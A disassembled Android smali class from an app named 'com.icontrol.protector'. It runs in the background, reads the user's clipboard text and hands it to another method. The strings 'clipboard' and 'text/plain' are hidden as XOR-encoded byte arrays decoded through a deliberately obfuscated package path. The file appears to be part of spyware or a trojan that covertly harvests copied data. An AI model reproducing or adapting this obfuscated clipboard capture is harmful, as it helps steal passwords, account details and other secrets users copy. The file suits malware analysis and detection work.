.class Lcom/icontrol/protector/o0$d;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/icontrol/protector/o0;->B0(Landroid/content/Context;)Ljava/lang/String;
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic e:Landroid/content/Context;

.field final synthetic f:Ljava/util/concurrent/CountDownLatch;


# direct methods
.method constructor <init>(Landroid/content/Context;Ljava/util/concurrent/CountDownLatch;)V
    .locals 0

    iput-object p1, p0, Lcom/icontrol/protector/o0$d;->e:Landroid/content/Context;

    iput-object p2, p0, Lcom/icontrol/protector/o0$d;->f:Ljava/util/concurrent/CountDownLatch;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 4

    :try_start_0
    iget-object v0, p0, Lcom/icontrol/protector/o0$d;->e:Landroid/content/Context;

    const/16 v1, 0x9

    new-array v1, v1, [B

    fill-array-data v1, :array_0

    const/16 v2, 0x8

    new-array v3, v2, [B

    fill-array-data v3, :array_1

    invoke-static {v1, v3}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/content/ClipboardManager;

    invoke-virtual {v0}, Landroid/content/ClipboardManager;->hasPrimaryClip()Z

    move-result v1

    if-eqz v1, :cond_0

    invoke-virtual {v0}, Landroid/content/ClipboardManager;->getPrimaryClipDescription()Landroid/content/ClipDescription;

    move-result-object v1

    invoke-virtual {v0}, Landroid/content/ClipboardManager;->getPrimaryClip()Landroid/content/ClipData;

    move-result-object v0

    if-eqz v0, :cond_0

    if-eqz v1, :cond_0

    const/16 v3, 0xa

    new-array v3, v3, [B

    fill-array-data v3, :array_2

    new-array v2, v2, [B

    fill-array-data v2, :array_3

    invoke-static {v3, v2}, La/b/c/d/e/f/g/h/i/j/k/l/m/o/p/aa/aaa/aaaa/aaab/aabb/aabbaa/ababaa/bababa/ac0;->a([B[B)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Landroid/content/ClipDescription;->hasMimeType(Ljava/lang/String;)Z

    move-result v1

    if-eqz v1, :cond_0

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Landroid/content/ClipData;->getItemAt(I)Landroid/content/ClipData$Item;

    move-result-object v0

    invoke-virtual {v0}, Landroid/content/ClipData$Item;->getText()Ljava/lang/CharSequence;

    move-result-object v0

    invoke-static {v0}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/icontrol/protector/o0;->u(Ljava/lang/String;)Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    :cond_0
    iget-object v0, p0, Lcom/icontrol/protector/o0$d;->f:Ljava/util/concurrent/CountDownLatch;

    invoke-virtual {v0}, Ljava/util/concurrent/CountDownLatch;->countDown()V

    return-void

    :array_0
    .array-data 1
        0x4bt
        -0x37t
        0x6ft
        -0x1ft
        0x5at
        0x1ct
        0x42t
        -0x32t
        0x4ct
    .end array-data

    nop

    :array_1
    .array-data 1
        0x28t
        -0x5bt
        0x6t
        -0x6ft
        0x38t
        0x73t
        0x23t
        -0x44t
    .end array-data

    :array_2
    .array-data 1
        0x2ct
        -0x71t
        0x1bt
        -0x1t
        -0x4ct
        -0x22t
        0x8t
        0x6bt
        0x31t
        -0x7ct
    .end array-data

    nop

    :array_3
    .array-data 1
        0x58t
        -0x16t
        0x63t
        -0x75t
        -0x65t
        -0x52t
        0x64t
        0xat
    .end array-data
.end method
